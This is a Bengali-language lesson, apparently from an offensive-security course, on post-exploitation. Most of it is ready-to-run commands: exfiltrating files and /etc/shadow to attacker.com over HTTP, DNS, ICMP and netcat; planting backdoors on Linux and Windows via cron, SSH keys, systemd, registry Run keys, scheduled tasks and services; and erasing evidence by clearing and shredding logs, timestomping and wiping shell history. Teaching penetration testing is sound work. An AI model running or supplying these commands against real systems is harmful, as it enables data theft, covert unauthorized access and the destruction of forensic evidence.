# ক্লাস ৩৩: Post-Exploitation ও Persistence 🔒

## 📌 এই ক্লাসে যা শিখবেন

- Post-Exploitation চেকলিস্ট
- Data Exfiltration
- Persistence Mechanisms (Linux ও Windows)
- Backdoor তৈরি
- Anti-Forensics

---

## ১. Post-Exploitation চেকলিস্ট

```
✅ Situational Awareness
├── whoami, hostname, OS version
├── Network info (IP, routes, DNS)
├── Other users ও sessions
├── Running processes ও services
├── Installed software
└── Security products (AV, EDR)

✅ Credential Harvesting
├── Memory dump (Mimikatz)
├── SAM/Shadow files
├── Browser saved passwords
├── SSH keys
├── Config files (.env, wp-config.php)
└── Cached credentials

✅ Lateral Movement
├── Network scan for other hosts
├── Shared drives/folders
├── RDP/SSH to other machines
├── Pass-the-Hash
└── Kerberos ticket reuse

✅ Data Discovery
├── Sensitive files (documents, DB)
├── PII / credentials
├── Source code
├── Intellectual property
└── Emails
```

---

## ২. Data Exfiltration

```bash
# HTTP/HTTPS
curl -X POST -d @sensitive_file.txt http://attacker.com/receive
python3 -m http.server 8080  # Attacker side

# DNS Exfiltration
# data কে DNS query হিসেবে পাঠানো
cat /etc/shadow | xxd -p | while read line; do dig $line.attacker.com; done

# ICMP Exfiltration
# data কে ICMP packet এ encode
hping3 --icmp --data 200 attacker.com -d 100

# Encrypted (ধরা কঠিন!)
tar czf - /sensitive/ | openssl enc -aes-256-cbc -pass pass:key | nc attacker.com 9999
```

---

## ৩. Persistence — Linux

```bash
# Cron Job
(crontab -l; echo "*/5 * * * * /tmp/.backdoor.sh") | crontab -

# SSH Authorized Keys
echo "ssh-rsa AAAA..." >> ~/.ssh/authorized_keys

# Systemd Service
cat > /etc/systemd/system/update.service << EOF
[Unit]
Description=System Update
[Service]
ExecStart=/tmp/.backdoor.sh
Restart=always
[Install]
WantedBy=multi-user.target
EOF
systemctl enable update.service

# .bashrc / .profile
echo '/tmp/.backdoor.sh &' >> ~/.bashrc

# LD_PRELOAD
# ম্যালিশাস shared library → প্রতিটি প্রসেসে লোড
```

---

## ৪. Persistence — Windows

```cmd
:: Registry Run Keys
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Update /t REG_SZ /d C:\backdoor.exe

:: Scheduled Task
schtasks /create /tn "SystemUpdate" /tr C:\backdoor.exe /sc onlogon /ru SYSTEM

:: WMI Event Subscription
:: প্রতি ৬০ সেকেন্ডে চলবে

:: Startup Folder
copy backdoor.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\"

:: DLL Hijacking
:: বৈধ অ্যাপের DLL search path এ ম্যালিশাস DLL

:: Service
sc create UpdateSvc binpath= "C:\backdoor.exe" start= auto
```

---

## ৫. Anti-Forensics

```bash
# Timestomp (Linux)
touch -r /etc/passwd /tmp/backdoor.sh    # timestamp কপি

# Log Clearing (Linux)
echo > /var/log/auth.log
echo > /var/log/syslog
shred -vfz -n 5 /var/log/auth.log       # সিকিউর ডিলিট

# History Clear
history -c
export HISTSIZE=0
unset HISTFILE

# Fileless Persistence
# মেমোরিতে চলে, ডিস্কে কিছু লেখে না
```

---

## ✅ চেকলিস্ট

- [ ] Post-exploitation enumeration পদ্ধতি জানি
- [ ] Data exfiltration techniques বুঝি
- [ ] Linux ও Windows persistence mechanisms জানি
- [ ] Anti-forensics কনসেপ্ট বুঝি

---

[⬅️ আগের ক্লাস](class-32.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩৪ — Pivoting ও Lateral Movement](class-34.md)
